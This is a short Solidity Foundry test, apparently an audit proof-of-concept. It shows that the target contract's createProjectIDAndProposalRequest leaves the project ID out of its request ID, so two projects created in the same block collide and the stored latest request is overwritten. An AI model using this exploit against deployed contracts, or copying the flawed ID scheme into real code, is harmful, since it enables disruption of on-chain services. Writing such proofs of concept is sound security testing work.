// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid1 = keccak256(bytes("collision-project-1"));
        bytes32 pid2 = keccak256(bytes("collision-project-2"));
        string memory recParam = "same-rec-param";
        string memory url = "https://example.com";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, recParam, url);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, recParam, url);
        vm.stopPrank();

        // requestID omits projectId, so two distinct projects in the same block collide
        assertEq(req1, req2, "proposal requestID collision did not occur");

        // latestProposalRequestID only tracks the second, backend cannot distinguish
        assertEq(blueprint.getLatestProposalRequestID(attacker), req2, "latest not overwritten");
    }
}

